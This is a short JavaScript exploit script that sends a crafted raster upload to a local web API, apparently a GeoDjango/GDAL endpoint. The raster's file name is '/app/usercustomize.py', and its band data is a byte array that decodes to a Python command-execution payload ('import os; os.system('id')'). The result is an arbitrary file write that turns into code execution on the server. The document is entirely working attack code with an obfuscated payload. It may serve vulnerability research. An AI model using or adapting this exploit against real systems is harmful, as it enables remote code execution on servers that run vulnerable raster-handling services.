const targetUrl = "http://127.0.0.1:8000/api/rasters/";
const rasterPayload = {
  driver: "EHdr",
  name: "/app/usercustomize.py",
  width: 32,
  height: 1,
  srid: 4326,
  nr_of_bands: 1,
  datatype: 1,
  bands: [{ data: [105, 109, 112, 111, 114, 116, 32, 111, 115, 59, 32, 111, 115, 46, 115, 121, 115, 116, 101, 109, 40, 39, 105, 100, 39, 41] }]
};

fetch(targetUrl, {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ rast: JSON.stringify(rasterPayload) })
});
